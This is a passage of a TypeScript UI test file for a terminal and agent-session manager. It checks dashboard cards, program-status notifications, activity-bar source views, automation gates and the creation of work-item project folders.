      key(dash(root), { key: "Escape" });
      expect(dash(root).classList.contains("active")).toBe(false);
      expect(drive(app).activeId).toBe(shellId);
      teardown(app, root);
    });

    it("groups the cards by open project with its badge, name and totals, then the workspace; closed projects stay out", async () => {
      const { root, app } = await mounted(
        [
          agentRecord({ record_id: "a1", project_id: 1 }),
          agentRecord({ record_id: "a2", name: "elsewhere", project_id: 2 }),
          shellRecord(),
        ],
        { project: true },
      );
      openDash(root);
      await FLUSH();
      expect([...dash(root).querySelectorAll<HTMLElement>(".chappa-dash-group")].map((g) => g.dataset.group)).toEqual(["p:1", "ws"]);
      const head = dash(root).querySelector<HTMLElement>('[data-group="p:1"] .chappa-dash-group-head')!;
      expect(head.querySelector(".chappa-dash-group-badge")?.children.length).toBe(1);
      expect(head.querySelector(".chappa-dash-group-name")?.textContent).toBe("chappa-ai");
      expect(head.querySelector(".chappa-dash-group-totals")?.textContent).toBe("0/1 running");
      expect(dash(root).querySelector('[data-group="ws"] .chappa-dash-group-name')?.textContent).toBe("Workspace");
      expect(groupCards(root, "p:1")).toEqual(["rec:a1"]);
      expect(groupCards(root, "ws")).toEqual(["rec:t1"]);
      expect(card(root, "rec:a2")).toBeNull();
      teardown(app, root);
    });

    it("a stopped record's card: dim dot, kind, last run, the summary as markdown, the session line, resume first", async () => {
      const base = resumableRecord();
      const { root, app } = await mounted(
        [{ ...base, last_run: { ...base.last_run!, summary: "# Build\n- **ok**\n<b>x</b>", summary_source: "osc" } }],
        { tools: [resumableTool()] },
      );
      openDash(root);
      await FLUSH();
      const c = card(root, "rec:a1");
      expect(c.querySelector(".chappa-dash-name")?.textContent).toBe("claude");
      expect(c.querySelector(".chappa-dash-kind")?.textContent).toBe("agent");
      expect(c.querySelector(".chappa-status-dot")?.className).toBe("chappa-status-dot exited dim");
      expect(c.querySelector(".chappa-dash-run")?.textContent).toBe("last run · exit 0 · ran 1m 0s · ended 2 min ago");
      expect(c.querySelector(".chappa-dash-summary .chappa-md h1")?.textContent).toBe("Build");
      expect(c.querySelector(".chappa-dash-summary strong")?.textContent).toBe("ok");
      expect(c.querySelector(".chappa-dash-summary b")).toBeNull();
      expect(c.querySelector(".chappa-dash-line")?.textContent).toBe("");
      expect(c.querySelector(".chappa-dash-session")?.textContent).toBe("Session saved · claude · …wxyz");
      expect(actionLabels(c)).toEqual(["↻ Resume last session", "▶ Start new session"]);
      teardown(app, root);
    });

    it("a live row's card: running dot, cpu and memory, attention, stop / restart; the group totals sum it", async () => {
      const { root, app } = await mounted([agentRecord()]);
      liveA1(app);
      openDash(root);
      statsDrive(app).applyStats(statsEvent(40, 12.4, 50 * 1024 * 1024, 2));
      const c = card(root, "rec:a1");
      expect(c.classList.contains("live")).toBe(true);
      expect(c.querySelector(".chappa-status-dot")?.className).toBe("chappa-status-dot running");
      expect(c.querySelector(".chappa-dash-stats")?.textContent).toBe("12%");
      expect(c.querySelector<HTMLElement>(".chappa-dash-stats")?.title).toBe("50.0 MB · 2 subprocesses");
      expect(c.querySelector(".chappa-dash-run")?.textContent).toBe("");
      expect(actionLabels(c)).toEqual(["■ Stop", "⟲ Restart"]);
      expect(dash(root).querySelector('[data-group="ws"] .chappa-dash-group-totals')?.textContent).toBe(
        "1/1 running · 12% · 50.0 MB",
      );
      const entries = drive(app).entries;
      entries.set(40, railReducer(entries.get(40)!, { type: "bell" }));
      drive(app).renderRail();
      expect(c.classList.contains("attention")).toBe(true);
      expect(c.querySelector(".chappa-dash-mark")?.textContent).toBe("!");
      teardown(app, root);
    });

    it("a card click fronts its row: the attached terminal, or the record card", async () => {
      const { root, app } = await mounted([agentRecord(), shellRecord()]);
      liveA1(app);
      openDash(root);
      card(root, "rec:a1").querySelector<HTMLElement>(".chappa-dash-name")!.click();
      await FLUSH();
      await FLUSH();
      expect(drive(app).activeId).toBe(40);
      expect(dash(root).classList.contains("active")).toBe(false);
      openDash(root);
      card(root, "rec:t1").click();
      expect(dash(root).classList.contains("active")).toBe(false);
      expect(pane(root).classList.contains("active")).toBe(true);
      expect(pane(root).querySelector(".chappa-record-title")?.textContent).toBe("pwsh is stopped");
      teardown(app, root);
    });

    it("Start on a stopped card goes through start_record, the rail's own start path", async () => {
      const { api, root, app } = await mounted([agentRecord()]);
      openDash(root);
      await FLUSH();
      card(root, "rec:a1").querySelector<HTMLButtonElement>('.chappa-dash-action[data-action="start"]')!.click();
      await FLUSH();
      await FLUSH();
      expect(api.startRecord).toHaveBeenCalledTimes(1);
      expect(vi.mocked(api.startRecord).mock.calls[0][0]).toBe("a1");
      const [termId, entry] = [...drive(app).entries][0];
      expect(entry.recordId).toBe("a1");
      expect(drive(app).activeId).toBe(termId);
      teardown(app, root);
    });

    it("a status or summary event repaints its one card in place and leaves the others alone", async () => {
      const { root, app } = await mounted([agentRecord(), agentRecord({ record_id: "a2", name: "codex" })]);
      liveA1(app);
      openDash(root);
      await FLUSH();
      const a1 = card(root, "rec:a1");
      const a2 = card(root, "rec:a2");
      const a2Run = a2.querySelector(".chappa-dash-run");
      const a2Html = a2.innerHTML;
      const entries = drive(app).entries;
      entries.set(40, railReducer(entries.get(40)!, { type: "status", status: "exited", exitCode: 3, at: 121_000 }));
      drive(app).renderRail();
      expect(card(root, "rec:a1")).toBe(a1);
      expect(a1.dataset.status).toBe("exited");
      expect(a1.querySelector(".chappa-dash-run")?.textContent).toBe("exited · code 3 · 1 min ago");
      expect(a2.querySelector(".chappa-dash-run")).toBe(a2Run);
      expect(a2.innerHTML).toBe(a2Html);

      app.applySummary(summaryEvent({ term_id: 40, record_id: "a1", run_uuid: "r9", summary: "## Done\nall green" }));
      expect(card(root, "rec:a1")).toBe(a1);
      expect(a1.querySelector(".chappa-dash-summary .chappa-md h2")?.textContent).toBe("Done");
      expect(a2.innerHTML).toBe(a2Html);
      teardown(app, root);
    });

    it("a json agent's card without a summary shows its last text event, read once from the ledger; History reads the runs", async () => {
      const { api, root, app } = await mounted([agentRecord()]);
      const base = agentRecord().last_run!;
      vi.mocked(api.getRecordRuns).mockResolvedValue([
        {
          ...base,
          tail_kind: "events",
          tail: [
            { id: 1, seq: 1, ts: 0, kind: "text", payload: { text: "Patched the parser.\nDetails below" } },
            { id: 1, seq: 2, ts: 0, kind: "text", payload: { text: "hmm", thinking: true } },
            { id: 1, seq: 3, ts: 0, kind: "turn_ended", payload: {} },
          ],
        },
      ]);
      openDash(root);
      await FLUSH();
      await FLUSH();
      const c = card(root, "rec:a1");
      expect(c.querySelector(".chappa-dash-line")?.textContent).toBe("Patched the parser.");
      expect(vi.mocked(api.getRecordRuns).mock.calls).toEqual([["a1", 1]]);
      // Repaints do not read again.
      drive(app).renderRail();
      await FLUSH();
      expect(api.getRecordRuns).toHaveBeenCalledTimes(1);
      c.querySelector<HTMLButtonElement>(".chappa-dash-history-toggle")!.click();
      await FLUSH();
      expect(vi.mocked(api.getRecordRuns).mock.calls.at(-1)).toEqual(["a1"]);
      expect(c.querySelectorAll(".chappa-dash-run-row").length).toBe(1);
      teardown(app, root);
    });
  });
});

// --- program status (OSC 777;status) ---------------------------------

describe("program status", () => {
  type StatusDriver = NotifyDriver & {
    applyProgramStatus: (p: ipc.TerminalProgramStatusEvent) => void;
    entries: Map<number, RailEntry>;
    collectActiveRows: () => ActiveRow[];
    center: NotifyCenter;
  };
  const report = (id: number, status: ipc.ProgramStatus): ipc.TerminalProgramStatusEvent => ({
    event: "term://program_status",
    term_id: id,
    seq: 0,
    status,
  });
  const railRow = (root: HTMLElement, name: string): HTMLElement =>
    [...root.querySelectorAll<HTMLElement>(".chappa-rail-item")].find((r) => r.textContent?.includes(name))!;

  it("blocked is the agent-waiting tier and notifies under the process name; working clears it", async () => {
    const { api, notified } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false });
    await app.mount();
    await app.newShell(); // id 1, hidden once id 2 opens
    await app.newShell(); // id 2 is active
    await FLUSH();
    const d = drive(app) as unknown as StatusDriver;
    d.windowFocused = false;
    d.applyProgramStatus(report(1, "blocked"));
    expect(d.entries.get(1)!.programStatus).toBe("blocked");
    const row = root.querySelector<HTMLElement>(".chappa-rail-item.attention")!;
    expect(row.dataset.attention).toBe("agent-waiting");
    expect(row.title).toContain("blocked, waiting for you");
    expect(d.collectActiveRows()[0]).toMatchObject({ termId: 1, attention: "agent-waiting" });
    // The notify decision ran, titled with the row's name.
    expect(notified).toEqual([["shell", "blocked, waiting for you"]]);
    expect(d.center.entries[0]).toMatchObject({ termId: 1, title: "shell", body: "blocked, waiting for you" });
    // A repeat is not news.
    d.applyProgramStatus(report(1, "blocked"));
    expect(notified.length).toBe(1);
    // Working takes the tier down (the notify badge stays until viewed,
    // as it does for an agent that was waiting).
    d.applyProgramStatus(report(1, "working"));
    expect(d.entries.get(1)!.programStatus).toBe("working");
    // No longer blocked: its waiting entry goes.
    expect(d.center.entries.some((e) => e.termId === 1 && e.waiting)).toBe(false);
    expect(d.collectActiveRows().find((r) => r.termId === 1)?.attention).toBe("badge");
    expect(railRow(root, "shell").dataset.attention).toBeUndefined();
    panelDispose(app);
  });

  it("done / failed badge a hidden row like a bell until it is viewed; idle takes that badge down", async () => {
    const { api } = stubApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false });
    await app.mount();
    await app.newShell();
    await app.newShell();
    await FLUSH();
    const d = drive(app) as unknown as StatusDriver;
    d.windowFocused = true;
    d.applyProgramStatus(report(1, "done"));
    expect(d.entries.get(1)!.bell).toBe(true);
    expect(d.entries.get(1)!.statusBadge).toBe(true);
    expect(root.querySelectorAll(".chappa-rail-bell").length).toBe(1);
    expect(d.collectActiveRows().find((r) => r.termId === 1)?.attention).toBe("badge");
    // Idle: the badge the report raised comes down.
    d.applyProgramStatus(report(1, "idle"));
    expect(d.entries.get(1)!.bell).toBe(false);
    expect(root.querySelectorAll(".chappa-rail-bell").length).toBe(0);
    // Failed, then viewed: activation clears it like any bell.
    d.applyProgramStatus(report(1, "failed"));
    expect(d.entries.get(1)!.bell).toBe(true);
    app.activate(1);
    expect(d.entries.get(1)!.bell).toBe(false);
    expect(d.entries.get(1)!.statusBadge).toBe(false);
    // A report on the row in view raises nothing.
    d.applyProgramStatus(report(1, "done"));
    expect(d.entries.get(1)!.bell).toBe(false);
    // A real bell is not taken down by a later working report.
    app.activate(2);
    d.applyBell(bellEvent(1));
    d.applyProgramStatus(report(1, "working"));
    expect(d.entries.get(1)!.bell).toBe(true);
    panelDispose(app);
  });

  it("the reducer drops the status on a dead entry and ignores a report there", () => {
    const entry = {
      id: 1,
      name: "x",
      status: "running",
      exitCode: null,
      title: null,
      activity: false,
      bell: false,
      attention: null,
    } as unknown as RailEntry;
    const blocked = railReducer(entry, { type: "programStatus", status: "blocked" });
    expect(blocked.programStatus).toBe("blocked");
    const dead = railReducer(blocked, { type: "status", status: "exited", exitCode: 0 });
    expect(dead.programStatus).toBeNull();
    expect(railReducer(dead, { type: "programStatus", status: "blocked" }).programStatus).toBeNull();
  });
});

describe("App source views", () => {
  type ViewsDriver = {
    entries: Map<number, RailEntry>;
    renderRail: () => void;
    activeId: number | null;
    windowFocused: boolean;
    center: NotifyCenter;
    focusCenterEntry: (e: NotifyCenter["entries"][number]) => void;
  };
  const vd = (app: App): ViewsDriver => app as unknown as ViewsDriver;

  /** A fake sources store: the listing, each (source, view)'s answer, and
   *  a way to fire `term://sources` events. */
  function fakeSources(listing: SourcesListing, answers: Record<string, unknown>) {
    let handler: ((e: ipc.SourcesEvent) => void) | null = null;
    let current = listing;
    const api: SourcesApi = {
      listSources: vi.fn(async () => current),
      sourceTrustAnswer: vi.fn(async () => current),
      sourceView: vi.fn(async (sourceId: string, view: string) => ({
        payload: answers[`${sourceId}/${view}`] ?? null,
        freshness: { asOf: "2026-01-15T10:00:00Z", refreshing: false, errors: [] },
      })),
      setSourceViewHidden: vi.fn(async (view: string, hidden: boolean) => {
        const set = new Set(current.hiddenViews);
        if (hidden) set.add(view);
        else set.delete(view);
        current = { ...current, hiddenViews: [...set] };
        return current;
      }),
      attachSource: vi.fn(async () => current),
      detachSource: vi.fn(async () => current),
      setSourcePromptPolicy: vi.fn(async () => current),
      listen: vi.fn(async (h: (e: ipc.SourcesEvent) => void) => {
        handler = h;
        return () => {};
      }),
    };
    return {
      store: new SourcesStore(api),
      api,
      emit: (e: ipc.SourcesEvent) => handler?.(e),
      setListing: (l: SourcesListing) => {
        current = l;
      },
    };
  }

  const fixtureAnswers = (): Record<string, unknown> => ({
    "fx/prs": sourceFixture("prs"),
    "fx/attention": sourceFixture("attention"),
    "fx/work": sourceFixture("work"),
  });

  async function mountedWithSources(listing: SourcesListing, answers: Record<string, unknown> = fixtureAnswers()) {
    const { api } = stubApi();
    const sources = fakeSources(listing, answers);
    const actions = vi.fn(async () => [] as ipc.SourceActionDto[]);
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({
      root,
      api,
      settings: stubSettings().store,
      confirm: async () => true,
      sources: sources.store,
      sourceActions: { actions, run: vi.fn(), openLink: vi.fn(async () => {}) },
    });
    await app.mount();
    await FLUSH();
    await FLUSH();
    return { api, root, app, sources, actions };
  }

  /** The source view tabs the activity bar shows, in bar order (the
   *  Automation tab, which no source feeds, has its own tests). */
  const entries = (root: HTMLElement): string[] =>
    [...root.querySelectorAll<HTMLElement>(".chappa-activity-bar .chappa-nav-tab:not([hidden])")]
      .map((e) => e.dataset.tab!)
      .filter((t) => t !== "projects" && t !== "automation");
  const entry = (root: HTMLElement, view: string): HTMLButtonElement =>
    root.querySelector<HTMLButtonElement>(`.chappa-activity-bar .chappa-nav-tab[data-tab="${view}"]`)!;
  const idle = (root: HTMLElement): string[] => entries(root).filter((v) => entry(root, v).classList.contains("idle"));
  const badge = (root: HTMLElement): string => entry(root, "attention").querySelector(".chappa-nav-badge")?.textContent ?? "";
  const BAR = ["work", "attention", "prs", "environment"];
  const page = (root: HTMLElement, view: string): HTMLElement | null =>
    root.querySelector<HTMLElement>(`.chappa-stack > .chappa-source-view[data-view="${view}"]`);
  const ALL = ["work", "prs", "attention", "environment"];
  const key = (el: HTMLElement, init: KeyboardEventInit): void => {
    el.dispatchEvent(new KeyboardEvent("keydown", { bubbles: true, cancelable: true, ...init }));
  };

  it("with no source, the activity bar still lists every view, the unserved ones quieter, and Needs you has no badge", async () => {
    const { root, app } = await mountedWithSources({ sources: [], hiddenViews: [] });
    expect(root.firstElementChild?.classList.contains("chappa-activity-bar")).toBe(true);
    expect(entries(root)).toEqual(BAR);
    expect(idle(root)).toEqual(["work", "prs", "environment"]);
    expect(entry(root, "attention").querySelector(".chappa-nav-label")?.textContent).toBe("Needs you");
    expect(badge(root)).toBe("");
    // The views are no longer listed inside the project sidebar.
    expect(root.querySelector(".chappa-rail .chappa-nav-tab")).toBeNull();
    expect(entry(root, "projects").classList.contains("selected")).toBe(true);
    panelDispose(app);
    root.remove();
  });

  it("the Automation tab: a page no source feeds before Projects, its gates in Needs you and its chip on Work rows, each opening the run", async () => {
    const { api } = stubApi();
    const sources = fakeSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] }, fixtureAnswers());
    const waiting = autoRun("r1", {
      item: { kind: "work-item", sourceId: "fx", key: "ABC-1", title: "Item", url: null },
      state: "waiting-person",
      currentStep: "publish",
      gates: [autoGate("g1")],
    });
    const automation = fakeAutomationApi({ stopped: false, runs: [waiting] });
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({
      root,
      api,
      settings: stubSettings().store,
      confirm: async () => true,
      sources: sources.store,
      sourceActions: { actions: vi.fn(async () => [] as ipc.SourceActionDto[]), run: vi.fn(), openLink: vi.fn(async () => {}) },
      automation,
    });
    await app.mount();
    await FLUSH();
    await FLUSH();
    const order = [...root.querySelectorAll<HTMLElement>(".chappa-activity-bar .chappa-nav-tab")].map((e) => e.dataset.tab);
    expect(order.slice(-2)).toEqual(["automation", "projects"]);
    const tab = entry(root, "automation");
    expect(tab.querySelector(".chappa-nav-label")?.textContent).toBe("Automation");
    expect(tab.querySelector(".chappa-nav-badge")?.textContent).toBe("1");
    expect(tab.title).toBe("Automation: 1 waiting on you");
    tab.click();
    const auto = page(root, "automation")!;
    expect(auto.classList.contains("active")).toBe(true);
    expect(tab.classList.contains("selected")).toBe(true);
    expect([...auto.querySelectorAll<HTMLElement>(".chappa-auto-row")].map((r) => r.dataset.id)).toEqual(["r1"]);
    // Needs you lists the gate under its run; it opens the run's page, and
    // the arrows step back one level each: the list, then Needs you.
    entry(root, "attention").click();
    const needs = page(root, "attention")!;
    expect(needs.querySelector('[data-section="automation-run:r1"]')).not.toBeNull();
    const gateRow = needs.querySelector<HTMLElement>('.chappa-needs-row[data-kind="gate"]')!;
    expect(gateRow.querySelector(".chappa-sv-title")?.textContent).toBe("Publish the draft pull request?");
    gateRow.querySelector<HTMLButtonElement>(".chappa-sv-title")!.click();
    expect(auto.classList.contains("active")).toBe(true);
    expect(auto.querySelector<HTMLElement>(".chappa-auto-run")?.dataset.run).toBe("r1");
    key(auto, { key: "Escape" });
    expect(auto.querySelector(".chappa-auto-run")).toBeNull();
    expect(auto.querySelector<HTMLButtonElement>(":scope > .chappa-sv-header > .chappa-back-arrow")?.getAttribute("aria-label")).toBe("Back to Needs you");
    key(auto, { key: "Escape" });
    expect(needs.classList.contains("active")).toBe(true);
    // The Work row's chip names the current step and opens the same run.
    entry(root, "work").click();
    const work = page(root, "work")!;
    const chip = work.querySelector<HTMLButtonElement>('.chappa-work-row[data-key="ABC-1"] .chappa-auto-chip')!;
    expect(chip.textContent).toBe("⟳ Publish");
    chip.click();
    expect(auto.classList.contains("active")).toBe(true);
    expect(auto.querySelector<HTMLElement>(".chappa-auto-run")?.dataset.run).toBe("r1");
    // The gate resolved: it leaves Needs you and the tab's count.
    automation.data = { stopped: false, runs: [{ ...waiting, state: "running", gates: [] }] };
    automation.emit();
    await FLUSH();
    expect(tab.querySelector(".chappa-nav-badge")?.textContent).toBe("");
    entry(root, "attention").click();
    expect(needs.querySelector('.chappa-needs-row[data-kind="gate"]')).toBeNull();
    panelDispose(app);
    root.remove();
  });

  it("without an automation engine the Automation tab is quieter and says how runs appear", async () => {
    const { root, app } = await mountedWithSources({ sources: [], hiddenViews: [] });
    const tab = entry(root, "automation");
    expect(tab.classList.contains("idle")).toBe(true);
    expect(tab.title).toBe("Automation: no runs yet");
    tab.click();
    const auto = page(root, "automation")!;
    expect(auto.querySelector(".chappa-sv-empty")?.textContent).toBe(RUNS_EMPTY);
    expect(auto.querySelector<HTMLButtonElement>(".chappa-auto-stop")?.hidden).toBe(true);
    entry(root, "projects").click();
    expect(auto.classList.contains("active")).toBe(false);
    panelDispose(app);
    root.remove();
  });

  it("a trusted source wakes the tabs it serves; the badge counts the yes rows; untrusted sources add nothing", async () => {
    const { root, app } = await mountedWithSources({
      sources: [sourceRow("fx", ALL), sourceRow("raw", ["prs"], { trusted: false, status: "needs_review" })],
      hiddenViews: [],
    });
    expect(entries(root)).toEqual(BAR);
    expect(idle(root)).toEqual([]);
    // 1 work approval + 5 PRs in yes buckets (waiting folded, not counted) + 4 attention items.
    expect(badge(root)).toBe("10");
    panelDispose(app);
    root.remove();
  });

  it("the Show switches: hiding PRs drops its entry and its rows from the badge; hiding Needs you drops that entry", async () => {
    const { root, app, sources } = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] });
    await sources.store.setViewHidden("prs", true);
    await FLUSH();
    expect(entries(root)).toEqual(["work", "attention", "environment"]);
    expect(badge(root)).toBe("5");
    await sources.store.setViewHidden("attention", true);
    await FLUSH();
    expect(entries(root)).toEqual(["work", "environment"]);
    await sources.store.setViewHidden("prs", false);
    await FLUSH();
    expect(entries(root)).toEqual(["work", "prs", "environment"]);
    panelDispose(app);
    root.remove();
  });

  it("a view opens in the stack like the dashboard; Back returns to the panel; the dashboard and a view hand over", async () => {
    const { root, app } = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] });
    await app.newShell();
    await FLUSH();
    const shellId = vd(app).activeId;
    expect(shellId).not.toBeNull();
    entry(root, "prs").click();
    const prs = page(root, "prs")!;
    expect(prs.classList.contains("active")).toBe(true);
    expect(vd(app).activeId).toBeNull();
    expect(entry(root, "prs").classList.contains("selected")).toBe(true);
    expect(entry(root, "prs").getAttribute("aria-selected")).toBe("true");
    // A view fills the right side: the project sidebar steps away.
    expect(root.querySelector<HTMLElement>(".chappa-rail")!.hidden).toBe(true);
    expect(prs.querySelectorAll(".chappa-pr-row").length).toBeGreaterThan(0);
    // The dashboard takes over; a view opened from it inherits what it covered.
    root.querySelector<HTMLButtonElement>(".chappa-dashboard-open")!.click();
    expect(prs.classList.contains("active")).toBe(false);
    expect(root.querySelector(".chappa-dashboard")?.classList.contains("active")).toBe(true);
    entry(root, "attention").click();
    expect(root.querySelector(".chappa-dashboard")?.classList.contains("active")).toBe(false);
    const needs = page(root, "attention")!;
    expect(needs.classList.contains("active")).toBe(true);
    needs.querySelector<HTMLButtonElement>(".chappa-back-arrow")!.click();
    expect(needs.classList.contains("active")).toBe(false);
    expect(vd(app).activeId).toBe(shellId);
    expect(root.querySelector<HTMLElement>(".chappa-rail")!.hidden).toBe(false);
    expect(entry(root, "projects").classList.contains("selected")).toBe(true);
    // The selected tab stays selected on a second click; Projects leaves it.
    entry(root, "prs").click();
    entry(root, "prs").click();
    expect(prs.classList.contains("active")).toBe(true);
    entry(root, "projects").click();
    expect(prs.classList.contains("active")).toBe(false);
    expect(vd(app).activeId).toBe(shellId);
    // A row activation hides the view too.
    entry(root, "prs").click();
    expect(prs.classList.contains("active")).toBe(true);
    app.activate(shellId!);
    expect(prs.classList.contains("active")).toBe(false);
    expect(entry(root, "projects").classList.contains("selected")).toBe(true);
    panelDispose(app);
    root.remove();
  });

  it("a view whose last source goes away stays on its tab and says so; switched off in Settings, it closes back to what it covered", async () => {
    const { root, app, sources } = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] });
    await app.newShell();
    await FLUSH();
    const shellId = vd(app).activeId;
    entry(root, "prs").click();
    sources.setListing({ sources: [], hiddenViews: [] });
    sources.emit({ event: "sources" });
    await FLUSH();
    expect(entries(root)).toEqual(BAR);
    expect(idle(root)).toEqual(["work", "prs", "environment"]);
    expect(page(root, "prs")?.classList.contains("active")).toBe(true);
    expect(page(root, "prs")?.querySelector(".chappa-sv-empty")?.textContent).toMatch(/^No trusted source serves pull requests/);
    sources.setListing({ sources: [], hiddenViews: ["prs"] });
    sources.emit({ event: "sources" });
    await FLUSH();
    expect(entries(root)).toEqual(["work", "attention", "environment"]);
    expect(page(root, "prs")?.classList.contains("active")).toBe(false);
    expect(vd(app).activeId).toBe(shellId);
    panelDispose(app);
    root.remove();
  });

  it("a trusted source serving work wakes the Work tab, first in the bar, with no count; its page lists the items", async () => {
    const { root, app } = await mountedWithSources({ sources: [sourceRow("fx", ["work"])], hiddenViews: [] });
    expect(entries(root)[0]).toBe("work");
    expect(idle(root)).toEqual(["prs", "environment"]);
    expect(entry(root, "work").querySelector(".chappa-nav-label")?.textContent).toBe("Work");
    expect(entry(root, "work").querySelector(".chappa-nav-badge")?.textContent).toBe("");
    expect(entry(root, "work").title).toBe("Work from fx (Ctrl+Shift+1)");
    entry(root, "work").click();
    const work = page(root, "work")!;
    expect(work.classList.contains("active")).toBe(true);
    // Assigned to me is on by default: the active ABC-1 is what shows.
    expect([...work.querySelectorAll<HTMLElement>(".chappa-work-row")].map((r) => r.dataset.key)).toContain("ABC-1");
    work.querySelector<HTMLButtonElement>(".chappa-back-arrow")!.click();
    expect(work.classList.contains("active")).toBe(false);
    panelDispose(app);
    root.remove();
  });

  /** The Work page mounted with a work-item project seam whose answers
   *  follow the settings store and what was created. */
  async function mountedWithItemProjects(over: { picked?: string | null; refused?: string } = {}) {
    const { api } = stubApi();
    const created: ipc.ProjectInfoDto = { id: 7, name: "ABC-1", path: "/work/items/ABC-1", icon: null, notificationLevel: null };
    api.pickDirectory = vi.fn(async () => (over.picked === undefined ? "/work/items" : over.picked));
    api.openProject = vi.fn(async () => ({ project: created, trustPending: false, trustPrompt: null, trustHash: "h", processes: [] }));
    const settings = stubSettings();
    let made = false;
    const items = {
      state: vi.fn(async (): Promise<ipc.WorkItemProjectDto> => {
        if (settings.store.get().workItemFolder === "") return { state: "unset" };
        if (over.refused) return { state: "refused", reason: over.refused };
        return made ? { state: "open", folder: created.path, project: created } : { state: "create", folder: created.path };
      }),
      create: vi.fn(async () => {
        made = true;
        return created;
      }),
      confirm: vi.fn(async () => true),
    };
    const errors: string[] = [];
    const sources = fakeSources({ sources: [sourceRow("fx", ["work"])], hiddenViews: [] }, fixtureAnswers());
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({
      root,
      api,
      settings: settings.store,
      confirm: async () => true,
      sources: sources.store,
      sourceActions: { actions: vi.fn(async () => [] as ipc.SourceActionDto[]), run: vi.fn(), openLink: vi.fn(async () => {}) },
      canBrowseDirectories: true,
      workItemProjects: items,
      showError: async (m) => void errors.push(m),
    });
    await app.mount();
    await FLUSH();
    await FLUSH();
    return { api, root, app, settings, items, errors, created };
  }

  /** Open ABC-1's row menu on the Work page and answer its entries. */
  async function workMenu(root: HTMLElement): Promise<HTMLButtonElement[]> {
    entry(root, "work").click();
    const work = page(root, "work")!;
    work.querySelector<HTMLButtonElement>('.chappa-work-row[data-key="ABC-1"] .chappa-dt-more')!.click();
    await FLUSH();
    return [...work.querySelectorAll<HTMLButtonElement>(".chappa-dt-menu-entry")];
  }

  it("a work item's Create project asks for the folder on first use, confirms, creates and switches to the project", async () => {
    const { api, root, app, settings, items } = await mountedWithItemProjects();
    const menu = await workMenu(root);
    expect(menu.map((b) => b.textContent)).toEqual(["Open details", "Create project"]);
    menu[1].click();
    await FLUSH();
    await FLUSH();
    // First use: the folder is asked for and saved, then the flow goes on.
    expect(api.pickDirectory).toHaveBeenCalledTimes(1);
    expect(vi.mocked(api.pickDirectory).mock.calls[0][0]).toBe("Choose the folder for work item projects");
    expect(settings.store.get().workItemFolder).toBe("/work/items");
    expect(items.confirm).toHaveBeenCalledWith(expect.stringContaining("Create the folder /work/items/ABC-1"), "Create project");
    expect(items.create).toHaveBeenCalledWith("ABC-1");
    // The switch: the Work page gives way and the project opens.
    expect(page(root, "work")!.classList.contains("active")).toBe(false);
    expect(api.openProject).toHaveBeenCalledWith(7);
    expect((app as unknown as { expandedProjectId: number | null }).expandedProjectId).toBe(7);
    // Now the entry reads Open project: no folder question, no confirm, no create.
    const again = await workMenu(root);
    expect(again.map((b) => b.textContent)).toEqual(["Open details", "Open project"]);
    again[1].click();
    await FLUSH();
    await FLUSH();
    expect(api.pickDirectory).toHaveBeenCalledTimes(1);
    expect(items.confirm).toHaveBeenCalledTimes(1);
    expect(items.create).toHaveBeenCalledTimes(1);
    expect(page(root, "work")!.classList.contains("active")).toBe(false);
    expect((app as unknown as { expandedProjectId: number | null }).expandedProjectId).toBe(7);
    panelDispose(app);
    root.remove();
  });

  it("a work item's Create project does nothing when the folder question is cancelled, and says why a key is refused", async () => {
    const cancelled = await mountedWithItemProjects({ picked: null });
    (await workMenu(cancelled.root))[1].click();
    await FLUSH();
    await FLUSH();
    expect(cancelled.settings.store.get().workItemFolder).toBe("");
    expect(cancelled.items.confirm).not.toHaveBeenCalled();
    expect(cancelled.items.create).not.toHaveBeenCalled();
    expect(cancelled.errors).toEqual([]);
    panelDispose(cancelled.app);
    cancelled.root.remove();

    const refused = await mountedWithItemProjects({ refused: 'the key "NUL" cannot be a folder name: Windows keeps that name for a device' });
    await refused.settings.store.update({ workItemFolder: "/work/items" });
    (await workMenu(refused.root))[1].click();
    await FLUSH();
    await FLUSH();
    expect(refused.items.create).not.toHaveBeenCalled();
    expect(refused.errors).toEqual(['Could not make a project for ABC-1: the key "NUL" cannot be a folder name: Windows keeps that name for a device']);
    expect(refused.api.openProject).not.toHaveBeenCalled();
    panelDispose(refused.app);
    refused.root.remove();
  });

  it("adding an existing folder says it already exists before anything is added", async () => {
    const { root, app, settings, items } = await mountedWithItemProjects();
    await settings.store.update({ workItemFolder: "/work/items" });
    items.state.mockImplementationOnce(async () => ({ state: "add", folder: "/work/items/ABC-1" }));
    items.state.mockImplementationOnce(async () => ({ state: "add", folder: "/work/items/ABC-1" }));
    items.confirm.mockImplementationOnce(async () => false);
    (await workMenu(root))[1].click();
    await FLUSH();
    await FLUSH();
    expect(items.confirm).toHaveBeenCalledWith(expect.stringContaining("/work/items/ABC-1 already exists"), "Add project");
    expect(items.create).not.toHaveBeenCalled();
    panelDispose(app);
    root.remove();
  });

  it("a Needs you item that opens a Work item opens the Work view at it; a Work item's PR chip opens the PRs view", async () => {
    const { root, app } = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] });
    entry(root, "attention").click();
    const needs = page(root, "attention")!;
    needs.querySelector<HTMLButtonElement>('.chappa-needs-row[data-id="att:fx|review-note-1"] .chappa-sv-title')!.click();
    const work = page(root, "work")!;
    expect(needs.classList.contains("active")).toBe(false);
    expect(work.classList.contains("active")).toBe(true);
    // ABC-2 is not assigned to me: the filter stepped aside to show it.
    const focused = work.querySelector<HTMLElement>(".chappa-work-row.focused");
    expect(focused?.dataset.key).toBe("ABC-2");
    expect(work.querySelector(".chappa-work-detail-title")?.textContent).toBe("ABC-2 Rename the web build step");
    // Drilled in from Needs you: Work's arrow goes back there.
    const arrow = (p: HTMLElement) => p.querySelector<HTMLButtonElement>(":scope > .chappa-sv-header > .chappa-back-arrow")!;
    expect(arrow(work).getAttribute("aria-label")).toBe("Back to Needs you");
    // The PRs view lists owner/repo#1, so ABC-1's chip opens it there, at the PR.
